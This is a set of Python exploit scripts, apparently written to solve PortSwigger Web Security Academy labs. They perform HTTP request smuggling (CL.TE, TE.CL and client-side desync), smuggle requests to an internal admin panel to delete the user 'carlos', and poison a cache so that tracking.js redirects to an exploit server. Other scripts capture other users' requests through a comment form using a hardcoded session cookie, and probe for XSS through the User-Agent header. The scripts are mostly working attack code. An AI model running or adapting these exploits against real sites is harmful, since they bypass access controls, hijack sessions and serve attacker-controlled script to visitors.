===== baseline2.py =====
```
import h2.connection, h2.config, socket, ssl

LAB_HOST = "0aad00b404a13c9b80687613005c008d.web-security-academy.net"

ctx = ssl.create_default_context()
ctx.set_alpn_protocols(["h2"])
sock = socket.create_connection((LAB_HOST, 443), timeout=10)
s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)

config = h2.config.H2Configuration(client_side=True, validate_outbound_headers=False, normalize_outbound_headers=False)
conn = h2.connection.H2Connection(config=config)
conn.initiate_connection()
s.sendall(conn.data_to_send())

headers = [
    (":method", "GET"),
    (":authority", LAB_HOST),
    (":scheme", "https"),
    (":path", "/"),
]
sid = conn.get_next_available_stream_id()
conn.send_headers(sid, headers, end_stream=True)
s.sendall(conn.data_to_send())

import h2.events
s.settimeout(8)
body = b""
resp_headers = []
try:
    while True:
        chunk = s.recv(65535)
        if not chunk:
            break
        events = conn.receive_data(chunk)
        for e in events:
            if isinstance(e, h2.events.ResponseReceived):
                resp_headers = e.headers
            if isinstance(e, h2.events.DataReceived):
                body += e.data
            if isinstance(e, h2.events.StreamEnded):
                raise StopIteration
except (StopIteration, socket.timeout):
    pass
s.close()

for name, val in resp_headers:
    print(name, ":", val)
print()
print("BODY LENGTH:", len(body))
```

===== baseline.py =====
```
import h2.connection, h2.config, socket, ssl

LAB_HOST = "0aad00b404a13c9b80687613005c008d.web-security-academy.net"

ctx = ssl.create_default_context()
ctx.set_alpn_protocols(["h2"])
sock = socket.create_connection((LAB_HOST, 443), timeout=10)
s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)

config = h2.config.H2Configuration(client_side=True, validate_outbound_headers=False, normalize_outbound_headers=False)
conn = h2.connection.H2Connection(config=config)
conn.initiate_connection()
s.sendall(conn.data_to_send())

headers = [
    (":method", "GET"),
    (":authority", LAB_HOST),
    (":scheme", "https"),
    (":path", "/"),
]
sid = conn.get_next_available_stream_id()
conn.send_headers(sid, headers, end_stream=True)
s.sendall(conn.data_to_send())

s.settimeout(8)
data = b""
try:
    while True:
        chunk = s.recv(65535)
        if not chunk:
            break
        data += chunk
except socket.timeout:
    pass
s.close()
print(data.decode(errors="replace")[:500])
```

===== bypass_cl_te_delete.py =====
```
#!/usr/bin/env python3
import socket, ssl, sys, re

HOST = sys.argv[1] if len(sys.argv) > 1 else "0a3a004903080c368025fdb500ef0052.web-security-academy.net"
PORT = 443

def build_payload(smuggled_body: bytes) -> bytes:
    """
    smuggled_body = the exact bytes of the inner smuggled request (headers+CRLFs+blank line+body),
    NOT including the leading "0\r\n\r\n" chunk terminator.
    Content-Length is computed automatically to match len("0\r\n\r\n" + smuggled_body).
    """
    chunked_content = b"0\r\n\r\n" + smuggled_body
    cl = len(chunked_content)
    head = (
        "POST / HTTP/1.1\r\n"
        "Host: {host}\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Content-Length: {cl}\r\n"
        "Transfer-Encoding: chunked\r\n"
        "\r\n"
    ).format(host=HOST, cl=cl).encode()
    return head + chunked_content

def send_and_read(sock, payload: bytes, label: str):
    sock.sendall(payload + payload)  # both copies, ONE write, no gap
    sock.settimeout(10)
    data = b""
    try:
        while True:
            chunk = sock.recv(4096)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    parts = [p for p in re.split(rb"(?=HTTP/1\.1 \d{3})", data) if p.strip()]
    print(f"--- {label}: {len(data)} bytes, {len(parts)} response(s) ---")
    for i, p in enumerate(parts, 1):
        status = p.split(b"\r\n", 1)[0].decode(errors="replace")
        print(f"  response {i}: {status}")
    print()
    return parts

def new_socket():
    ctx = ssl.create_default_context()
    raw = socket.create_connection((HOST, PORT), timeout=10)
    return ctx.wrap_socket(raw, server_hostname=HOST)

# --- Step 1: bare smuggled GET /admin, see it blocked (no Host header) ---
smuggled1 = b"GET /admin HTTP/1.1\r\nX-Ignore: X\r\n\r\n"
send_and_read(new_socket(), build_payload(smuggled1), "Step 1 (no Host on smuggled req)")

# --- Step 2: add Host: localhost, see it blocked (host header conflict) ---
smuggled2 = b"GET /admin HTTP/1.1\r\nHost: localhost\r\nX-Ignore: X\r\n\r\n"
send_and_read(new_socket(), build_payload(smuggled2), "Step 2 (Host: localhost, still conflicts)")

# --- Step 3: make it a POST with its own Content-Length so next pipelined bytes get absorbed as body ---
smuggled3 = (
    b"GET /admin HTTP/1.1\r\n"
    b"Host: localhost\r\n"
    b"Content-Type: application/x-www-form-urlencoded\r\n"
    b"Content-Length: 10\r\n"
    b"\r\n"
    b"x="
)
send_and_read(new_socket(), build_payload(smuggled3), "Step 3 (admin panel should load)")

# --- Step 4: same shape, but delete carlos ---
smuggled4 = (
    b"GET /admin/delete?username=carlos HTTP/1.1\r\n"
    b"Host: localhost\r\n"
    b"Content-Type: application/x-www-form-urlencoded\r\n"
    b"Content-Length: 10\r\n"
    b"\r\n"
    b"x="
)
send_and_read(new_socket(), build_payload(smuggled4), "Step 4 (delete carlos)")

print("Now refresh the actual lab page in your browser to check the Solved banner.")
```

===== bypass_cl_te_v2.py =====
```
#!/usr/bin/env python3
import socket, ssl, sys, re

HOST = sys.argv[1] if len(sys.argv) > 1 else "0a3a004903080c368025fdb500ef0052.web-security-academy.net"
PORT = 443

def build_payload(smuggled_body: bytes) -> bytes:
    chunked_content = b"0\r\n\r\n" + smuggled_body
    cl = len(chunked_content)
    head = (
        "POST / HTTP/1.1\r\n"
        "Host: {host}\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Content-Length: {cl}\r\n"
        "Transfer-Encoding: chunked\r\n"
        "\r\n"
    ).format(host=HOST, cl=cl).encode()
    return head + chunked_content

def recv_one_response(sock, timeout=6):
    sock.settimeout(timeout)
    data = b""
    try:
        while b"\r\n\r\n" not in data:
            chunk = sock.recv(4096)
            if not chunk:
                return data, False
            data += chunk
    except socket.timeout:
        return data, False
    head, _, body_so_far = data.partition(b"\r\n\r\n")
    m = re.search(rb"Content-Length:\s*(\d+)", head, re.IGNORECASE)
    closed = False
    if m:
        want = int(m.group(1))
        try:
            while len(body_so_far) < want:
                chunk = sock.recv(4096)
                if not chunk:
                    closed = True
                    break
                body_so_far += chunk
        except socket.timeout:
            pass
    else:
        sock.settimeout(1.5)
        try:
            while True:
                chunk = sock.recv(4096)
                if not chunk:
                    closed = True
                    break
                body_so_far += chunk
        except socket.timeout:
            pass
    return head + b"\r\n\r\n" + body_so_far, closed

def run_step(payload: bytes, label: str):
    ctx = ssl.create_default_context()
    raw = socket.create_connection((HOST, PORT), timeout=10)
    sock = ctx.wrap_socket(raw, server_hostname=HOST)

    sock.sendall(payload)
    r1, closed1 = recv_one_response(sock, timeout=6)
    status1 = r1.split(b"\r\n", 1)[0].decode(errors="replace") if r1 else "<no data>"

    r2 = b""
    status2 = "<not sent - conn closed after response 1>"
    if not closed1:
        try:
            sock.sendall(payload)
            r2, _ = recv_one_response(sock, timeout=6)
            status2 = r2.split(b"\r\n", 1)[0].decode(errors="replace") if r2 else "<no data on 2nd>"
        except (BrokenPipeError, ConnectionResetError) as e:
            status2 = f"<send failed: {e}>"

    sock.close()

    print(f"=== {label} ===")
    print(f"  resp1: {status1}  (closed_after={closed1}, {len(r1)} bytes)")
    print(f"  resp2: {status2}  ({len(r2)} bytes)")
    body2 = r2.split(b"\r\n\r\n", 1)[1] if b"\r\n\r\n" in r2 else r2
    if b"users" in body2.lower() or b"admin panel" in body2.lower():
        print("  [!] 'admin'/'users' content detected in response 2 body - likely landed!")
    print()
    return r1, r2

run_step(build_payload(b"GET /admin HTTP/1.1\r\nX-Ignore: X\r\n\r\n"), "Step A: no Host on smuggled req")
run_step(build_payload(b"GET /admin HTTP/1.1\r\nHost: localhost\r\nX-Ignore: X\r\n\r\n"), "Step B: Host: localhost added")

smuggledC = (
    b"GET /admin HTTP/1.1\r\n"
    b"Host: localhost\r\n"
    b"Content-Type: application/x-www-form-urlencoded\r\n"
    b"Content-Length: 10\r\n"
    b"\r\n"
    b"x="
)
run_step(build_payload(smuggledC), "Step C: inner CL absorbs next request's headers")

smuggledD = (
    b"GET /admin/delete?username=carlos HTTP/1.1\r\n"
    b"Host: localhost\r\n"
    b"Content-Type: application/x-www-form-urlencoded\r\n"
    b"Content-Length: 10\r\n"
    b"\r\n"
    b"x="
)
run_step(build_payload(smuggledD), "Step D: delete carlos")

print("Done. Refresh the lab page to check Solved banner.")
```

===== cache_poison2.py =====
```
import socket, ssl, time

LAB_HOST = "0a7c00fb039e7e0180da176f0018007f.web-security-academy.net"
EXPLOIT_HOST = "exploit-0abb005003f57edc8004169201970027.exploit-server.net"

def send_raw(raw_bytes, timeout=6):
    ctx = ssl.create_default_context()
    sock = socket.create_connection((LAB_HOST, 443), timeout=10)
    s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)
    s.sendall(raw_bytes)
    s.settimeout(timeout)
    data = b""
    try:
        while True:
            chunk = s.recv(65535)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    s.close()
    return data

def build_smuggle(target_host):
    smuggled = (
        f"GET /post/next?postId=3 HTTP/1.1\r\n"
        f"Host: {target_host}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 10\r\n"
        f"\r\n"
        f"x=1"
    )
    body = "0\r\n\r\n" + smuggled
    req = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"{body}"
    )
    return req.encode()

def check_tracking():
    req = (
        f"GET /resources/js/tracking.js HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Connection: close\r\n\r\n"
    ).encode()
    return send_raw(req)

attempt = 0
while True:
    attempt += 1
    send_raw(build_smuggle(EXPLOIT_HOST), timeout=3)
    time.sleep(0.3)
    resp = check_tracking()
    status = resp.split(b"\r\n", 1)[0] if resp else b"(none)"
    is_hit = b"302" in status or EXPLOIT_HOST.encode() in resp
    print(f"[{attempt}] {status} hit={is_hit}")

    if is_hit:
        print(">>> Possible poison. Re-checking tracking.js 5 times rapidly to confirm cache persistence...")
        for j in range(5):
            time.sleep(1)
            recheck = check_tracking()
            rstatus = recheck.split(b"\r\n", 1)[0] if recheck else b"(none)"
            cache_line = b"(no X-Cache header)"
            for line in recheck.split(b"\r\n"):
                if line.lower().startswith(b"x-cache"):
                    cache_line = line
            is_still_hit = b"302" in rstatus or EXPLOIT_HOST.encode() in recheck
            print(f"    recheck[{j}] {rstatus} {cache_line} still_poisoned={is_still_hit}")
        break

    if attempt >= 80:
        print("Stopping after 80 attempts.")
        break
    time.sleep(0.5)
```

===== cache_poison.py =====
```
import socket, ssl, time

LAB_HOST = "0a7c00fb039e7e0180da176f0018007f.web-security-academy.net"
EXPLOIT_HOST = "exploit-0abb005003f57edc8004169201970027.exploit-server.net"

def send_raw(raw_bytes, timeout=6):
    ctx = ssl.create_default_context()
    sock = socket.create_connection((LAB_HOST, 443), timeout=10)
    s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)
    s.sendall(raw_bytes)
    s.settimeout(timeout)
    data = b""
    try:
        while True:
            chunk = s.recv(65535)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    s.close()
    return data

def build_smuggle(target_host):
    smuggled = (
        f"GET /post/next?postId=3 HTTP/1.1\r\n"
        f"Host: {target_host}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 10\r\n"
        f"\r\n"
        f"x=1"
    )
    body = "0\r\n\r\n" + smuggled
    req = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"{body}"
    )
    return req.encode()

def check_tracking():
    req = (
        f"GET /resources/js/tracking.js HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Connection: close\r\n\r\n"
    ).encode()
    return send_raw(req)

import sys
mode = sys.argv[1] if len(sys.argv) > 1 else "confirm"

if mode == "confirm":
    print("Confirming redirect hijack against exploit host...")
    for i in range(6):
        resp = send_raw(build_smuggle(EXPLOIT_HOST))
        status = resp.split(b"\r\n", 1)[0] if resp else b"(none)"
        print(f"[{i}] status={status} len={len(resp)}")
        time.sleep(0.5)

elif mode == "poison":
    print("Poisoning cache, then checking tracking.js. Repeats until redirect seen.")
    attempt = 0
    while True:
        attempt += 1
        send_raw(build_smuggle(EXPLOIT_HOST), timeout=3)
        time.sleep(0.3)
        resp = check_tracking()
        status = resp.split(b"\r\n", 1)[0] if resp else b"(none)"
        is_redirect = b"302" in status or EXPLOIT_HOST.encode() in resp
        print(f"[{attempt}] tracking.js status={status} redirect_to_exploit={is_redirect}")
        if is_redirect:
            print("### CACHE POISONED - confirm by repeating tracking.js check ###")
            break
        if attempt >= 60:
            print("Stopping after 60 attempts.")
            break
        time.sleep(1)
```

===== capture_self.py =====
```
import socket, ssl, time

LAB_HOST = "0a63008804a78542800f53f500050061.h1-web-security-academy.net"
SESSION = "tg7IqfOSt9E6rqhJFm3DCUtS9CysQiTs"
LAB_ANALYTICS = "mgf5BXnxup3zjaaUcwm86sLyywJ3kqPPOMlhTemoVp1C0t8VFYTNLdzRaXAKFriwn5hWqG3ow3TRSdK1FvKKRZiZExhRlcdBIw5jOVQgtccM0jmUsqcdtS4PTfvUZtGRsTqBVMafg0RJhSuzWUptbI2GW0RlT71UWQTgXpmRG1dVjQMVcsMhoSQutSuqJ61Zs6sQhHm1nIVzFAqLQ18SdkiqceUXGsNtEXlwST5f4r90bprop5i6LlNyTdXKEZtt"
CSRF = "AZO9qnI0irsfj1nbwuRs3nws9iqjt2mQ"

def make_comment_body(capture_len):
    fixed = f"csrf={CSRF}&postId=1&name=wiener&email=wiener@web-security-academy.net&website=https://ginandjuice.shop&comment="
    inner = (
        f"POST /en/post/comment HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Cookie: session={SESSION}; _lab_analytics={LAB_ANALYTICS}\r\n"
        f"Content-Length: {capture_len}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Connection: keep-alive\r\n"
        f"\r\n"
        f"{fixed}"
    )
    return inner, len(fixed)

def attempt(capture_extra):
    inner, fixed_len = make_comment_body(0)  # placeholder, recompute below
    capture_len = fixed_len + capture_extra
    inner, _ = make_comment_body(capture_len)

    req1 = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Connection: keep-alive\r\n"
        f"Content-Length: {len(inner)}\r\n"
        f"\r\n"
        f"{inner}"
    ).encode()

    req2 = f"GET /capture-me HTTP/1.1\r\nHost: {LAB_HOST}\r\n\r\n".encode()

    ctx = ssl.create_default_context()
    sock = socket.create_connection((LAB_HOST, 443), timeout=10)
    s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)
    s.sendall(req1)
    s.settimeout(3)
    try:
        while True:
            c = s.recv(65535)
            if not c: break
    except socket.timeout:
        pass
    s.sendall(req2)
    s.settimeout(3)
    r2 = b""
    try:
        while True:
            c = s.recv(65535)
            if not c: break
            r2 += c
    except socket.timeout:
        pass
    s.close()
    return r2.split(b"\r\n",1)[0], fixed_len, capture_len

for extra in [40, 60, 80]:
    status, fixed_len, capture_len = attempt(extra)
    print(f"extra={extra} fixed_len={fixed_len} capture_len={capture_len} -> {status}")
    time.sleep(0.5)
```

===== check_carlos2.py =====
```
import socket, ssl, time

LAB_HOST = "0a20009a03ee22e283a27447007500e5.web-security-academy.net"

def smuggle(inner_req):
    inner_bytes = inner_req.encode()
    headers = (
        f"POST /resources HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Connection: keep-alive\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(inner_bytes)}\r\n"
        f"\r\n"
    ).encode()
    flush_req = headers + inner_bytes

    ctx = ssl.create_default_context()
    sock = socket.create_connection((LAB_HOST, 443), timeout=90)
    s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)

    print("sending headers...")
    s.sendall(headers)
    print("pausing 61s...")
    time.sleep(61)
    print("sending smuggled body...")
    s.sendall(inner_bytes)
    print("sending flush copy...")
    s.sendall(flush_req)

    s.settimeout(20)
    data = b""
    try:
        while True:
            chunk = s.recv(65535)
            print(f"got {len(chunk)} bytes")
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        print("timeout waiting for more")
    except Exception as e:
        print(f"EXCEPTION: {e}")
    s.close()
    return data.decode(errors="replace")

admin_req = "GET /admin/ HTTP/1.1\r\nHost: localhost\r\n\r\n"
resp = smuggle(admin_req)
print("----- RAW RESPONSE -----")
print(resp)
print("----- LENGTH -----")
print(len(resp))
```

===== check_carlos.py =====
```
import socket, ssl, time

LAB_HOST = "0a20009a03ee22e283a27447007500e5.web-security-academy.net"

def smuggle(inner_req):
    inner_bytes = inner_req.encode()
    headers = (
        f"POST /resources HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Connection: keep-alive\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(inner_bytes)}\r\n"
        f"\r\n"
    ).encode()
    flush_req = headers + inner_bytes

    ctx = ssl.create_default_context()
    sock = socket.create_connection((LAB_HOST, 443), timeout=90)
    s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)

    s.sendall(headers)
    time.sleep(61)
    s.sendall(inner_bytes)
    s.sendall(flush_req)

    s.settimeout(20)
    data = b""
    try:
        while True:
            chunk = s.recv(65535)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    s.close()
    return data.decode(errors="replace")

admin_req = "GET /admin/ HTTP/1.1\r\nHost: localhost\r\n\r\n"
print("Checking current admin panel state...")
resp = smuggle(admin_req)

if "carlos" in resp:
    print("\n>>> carlos IS STILL THERE — delete has NOT actually worked yet.")
else:
    print("\n>>> carlos is GONE — delete worked! Refresh the real lab page now.")
```

===== check_email.py =====
```
import requests, re

EXPLOIT_ID = "0a3a006f034f95df815d2e75016f0071"
EMAIL_API = f"https://exploit-{EXPLOIT_ID}.exploit-server.net"

r = requests.get(f"{EMAIL_API}/email", timeout=15)
html = r.text

# print every row
rows = re.findall(r'<tr>(.*?)</tr>', html, re.DOTALL)
for row in rows[1:]:
    cells = re.findall(r'<td[^>]*>(.*?)</td>', row, re.DOTALL)
    if cells:
        print("----")
        for c in cells:
            print(repr(c.strip()[:300]))

print("\n\n=== Does body mention carlos@ginandjuice.shop? ===")
print("carlos@ginandjuice.shop" in html)

# find confirmation links
links = re.findall(r'href="(https://[^"]*confirm[^"]*)"', html)
print("\nconfirmation links found:")
for l in links:
    print(l)
```

===== check_raw.py =====
```
import requests, re

LAB = "https://0a72000803b605ef80aba3ee002b0069.web-security-academy.net"
USER, PASS = "wiener", "peter"

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

s = requests.Session()
s.headers.update({"User-Agent": "Mozilla/5.0"})
r = s.get(f"{LAB}/login", timeout=10)
csrf = get_csrf(r.text)
s.post(f"{LAB}/login", data={"csrf": csrf, "username": USER, "password": PASS}, timeout=10)

r = s.get(f"{LAB}/cart", timeout=10)
print("Lab status line:", "is-notsolved" in r.text, "is-solved" in r.text)
print("---- cart body ----")
idx = r.text.find("<p><strong>Cart</strong></p>")
print(r.text[idx:idx+1500])
```

===== check_unescaped.py =====
```
import urllib.request, ssl

LAB_HOST = "0ab1007e0413bbe3815d2fb300130085.web-security-academy.net"
ctx = ssl.create_default_context()

marker = 'POC"><script>alert(1)</script>"XXX'

for pid in range(1, 8):
    req = urllib.request.Request(
        f"https://{LAB_HOST}/post?postId={pid}",
        headers={"User-Agent": marker}
    )
    try:
        with urllib.request.urlopen(req, context=ctx, timeout=10) as resp:
            body = resp.read().decode(errors="replace")
        raw_hit = "<script>alert(1)</script>" in body
        print(f"postId={pid} UNESCAPED_SCRIPT_TAG={raw_hit}")
        if raw_hit:
            idx = body.find(marker)
            print(f"  context: ...{body[max(0,idx-60):idx+80]}...")
    except Exception as e:
        print(f"postId={pid} error={e}")
```

===== confirm2.py =====
```
import socket, ssl, time

LAB_HOST = "0a65004804aee6fd82987e54007f0003.web-security-academy.net"

def open_conn():
    ctx = ssl.create_default_context()
    sock = socket.create_connection((LAB_HOST, 443), timeout=10)
    return ctx.wrap_socket(sock, server_hostname=LAB_HOST)

def recv_all(s, timeout=5):
    s.settimeout(timeout)
    data = b""
    try:
        while True:
            chunk = s.recv(65535)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    return data

def test_clte():
    body = "0\r\n\r\nX"
    req = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 4\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"{body}"
    ).encode()
    s = open_conn()
    s.sendall(req)
    r1 = recv_all(s, timeout=2)
    s.sendall(req)
    r2 = recv_all(s, timeout=3)
    s.close()
    print("CL.TE: r1 status:", r1.split(b'\r\n',1)[0], "| r2 status:", r2.split(b'\r\n',1)[0])
    print("r2 body:", r2.decode(errors="replace")[:300])

def test_tecl():
    body = "5c\r\nGPOST / HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 15\r\n\r\nx=1\r\n0\r\n\r\n\r\n"
    req = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 4\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"{body}"
    ).encode()
    s = open_conn()
    s.sendall(req)
    r1 = recv_all(s, timeout=2)
    s.sendall(req)
    r2 = recv_all(s, timeout=3)
    s.close()
    print("TE.CL: r1 status:", r1.split(b'\r\n',1)[0], "| r2 status:", r2.split(b'\r\n',1)[0])
    print("r2 body:", r2.decode(errors="replace")[:300])

print("=== CL.TE ===")
test_clte()
print()
time.sleep(1)
print("=== TE.CL ===")
test_tecl()
```

===== confirm3.py =====
```
import socket, ssl, time

LAB_HOST = "0a65004804aee6fd82987e54007f0003.web-security-academy.net"

def open_conn():
    ctx = ssl.create_default_context()
    sock = socket.create_connection((LAB_HOST, 443), timeout=10)
    return ctx.wrap_socket(sock, server_hostname=LAB_HOST)

def recv_all(s, timeout=6):
    s.settimeout(timeout)
    data = b""
    try:
        while True:
            chunk = s.recv(65535)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    return data

def test_clte():
    body = "0\r\n\r\nX"
    req = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 4\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"Connection: keep-alive\r\n"
        f"\r\n"
        f"{body}"
    ).encode()
    s = open_conn()
    s.sendall(req)
    r1 = recv_all(s, timeout=5)
    print("CL.TE r1:", r1.decode(errors='replace')[:200])
    s.sendall(req)
    r2 = recv_all(s, timeout=5)
    s.close()
    print("CL.TE r2:", r2.decode(errors='replace')[:300])

def test_tecl():
    body = "5c\r\nGPOST / HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 15\r\n\r\nx=1\r\n0\r\n\r\n\r\n"
    req = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 4\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"Connection: keep-alive\r\n"
        f"\r\n"
        f"{body}"
    ).encode()
    s = open_conn()
    s.sendall(req)
    r1 = recv_all(s, timeout=5)
    print("TE.CL r1:", r1.decode(errors='replace')[:200])
    s.sendall(req)
    r2 = recv_all(s, timeout=5)
    s.close()
    print("TE.CL r2:", r2.decode(errors='replace')[:300])

print("=== CL.TE ===")
test_clte()
print()
time.sleep(1)
print("=== TE.CL ===")
test_tecl()
```

===== confirm4.py =====
```
import socket, ssl, time

LAB_HOST = "0a65004804aee6fd82987e54007f0003.web-security-academy.net"

def open_conn():
    ctx = ssl.create_default_context()
    sock = socket.create_connection((LAB_HOST, 443), timeout=10)
    return ctx.wrap_socket(sock, server_hostname=LAB_HOST)

def timed_request(req, timeout=10):
    s = open_conn()
    start = time.time()
    s.sendall(req)
    s.settimeout(timeout)
    data = b""
    try:
        while True:
            chunk = s.recv(65535)
            if not chunk: break
            data += chunk
    except socket.timeout:
        pass
    elapsed = time.time() - start
    s.close()
    return elapsed, data

# TE.CL timing test: CL covers only "5c\r\n" (4 bytes), backend (TE) expects 92 more bytes -> hangs
def test_tecl_timing():
    body = f"5c\r\nGET /404 HTTP/1.1\r\nHost: {LAB_HOST}\r\nFoo: x\r\n\r\n0\r\n\r\n"
    req = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 4\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"{body}"
    ).encode()
    elapsed, data = timed_request(req, timeout=10)
    print(f"TE.CL timing test: {elapsed:.2f}s, response: {data[:100]}")

# CL.TE timing test: CL covers "0\r\n\r\nX" (6 bytes), backend (CL) stops reading body after 0 chunk marker is irrelevant, front-end (TE) thinks body ends at 0-chunk, leftover X starts a new request -> next request on conn hangs
def test_clte_timing():
    body = "0\r\n\r\nX"
    req = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"{body}"
    ).encode()
    elapsed, data = timed_request(req, timeout=10)
    print(f"CL.TE timing test: {elapsed:.2f}s, response: {data[:100]}")

print("=== TE.CL timing (expect SLOW ~10s if vulnerable) ===")
test_tecl_timing()
print()
print("=== CL.TE timing (expect FAST if vulnerable) ===")
test_clte_timing()
```

===== confirm_desync2.py =====
```
import socket, ssl

LAB_HOST = "0a63008804a78542800f53f500050061.h1-web-security-academy.net"

body = "GET /hopefully404 HTTP/1.1\r\nFoo: x"

req1 = (
    f"POST / HTTP/1.1\r\n"
    f"Host: {LAB_HOST}\r\n"
    f"Connection: keep-alive\r\n"
    f"Content-Length: {len(body)}\r\n"
    f"\r\n"
    f"{body}"
).encode()

req2 = (
    f"GET / HTTP/1.1\r\n"
    f"Host: {LAB_HOST}\r\n"
    f"Connection: close\r\n"
    f"\r\n"
).encode()

ctx = ssl.create_default_context()
sock = socket.create_connection((LAB_HOST, 443), timeout=10)
s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)

s.sendall(req1)
s.settimeout(3)
r1 = b""
try:
    while True:
        c = s.recv(65535)
        if not c: break
        r1 += c
except socket.timeout:
    pass
print("r1 status:", r1.split(b"\r\n",1)[0])

s.sendall(req2)
s.settimeout(5)
r2 = b""
try:
    while True:
        c = s.recv(65535)
        if not c: break
        r2 += c
except socket.timeout:
    pass
s.close()
print("r2 status:", r2.split(b"\r\n",1)[0])
print(r2.decode(errors="replace")[:300])
```

===== confirm_desync.py =====
```
import socket, ssl, time

LAB_HOST = "0a63008804a78542800f53f500050061.h1-web-security-academy.net"

ctx = ssl.create_default_context()
sock = socket.create_connection((LAB_HOST, 443), timeout=10)
s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)

req = (
    f"POST / HTTP/1.1\r\n"
    f"Host: {LAB_HOST}\r\n"
    f"Content-Length: 10\r\n"
    f"Connection: close\r\n"
    f"\r\n"
).encode()

start = time.time()
s.sendall(req)
s.settimeout(6)
data = b""
try:
    while True:
        chunk = s.recv(65535)
        if not chunk:
            break
        data += chunk
except socket.timeout:
    pass
elapsed = time.time() - start
s.close()
print(f"elapsed: {elapsed:.2f}s")
print(data[:200])
```

===== confirm.py =====
```
import socket, ssl

LAB_HOST = "0a65004804aee6fd82987e54007f0003.web-security-academy.net"

def send_raw(raw_bytes, timeout=6):
    ctx = ssl.create_default_context()
    sock = socket.create_connection((LAB_HOST, 443), timeout=10)
    s = ctx.wrap_socket(sock, server_hostname=LAB_HOST)
    s.sendall(raw_bytes)
    s.settimeout(timeout)
    data = b""
    try:
        while True:
            chunk = s.recv(65535)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    s.close()
    return data

def test_clte():
    body = "0\r\n\r\nX"
    req = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 4\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"{body}"
    ).encode()
    r1 = send_raw(req, timeout=3)
    r2 = send_raw(req, timeout=3)
    print("CL.TE test, 2nd response status:", r2.split(b"\r\n",1)[0])
    print(r2.decode(errors="replace")[:300])

def test_tecl():
    body = "5c\r\nGPOST / HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 15\r\n\r\nx=1\r\n0\r\n\r\n\r\n"
    req = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {LAB_HOST}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 4\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"{body}"
    ).encode()
    r1 = send_raw(req, timeout=3)
    r2 = send_raw(req, timeout=3)
    print("TE.CL test, 2nd response status:", r2.split(b"\r\n",1)[0])
    print(r2.decode(errors="replace")[:300])

print("=== CL.TE ===")
test_clte()
print()
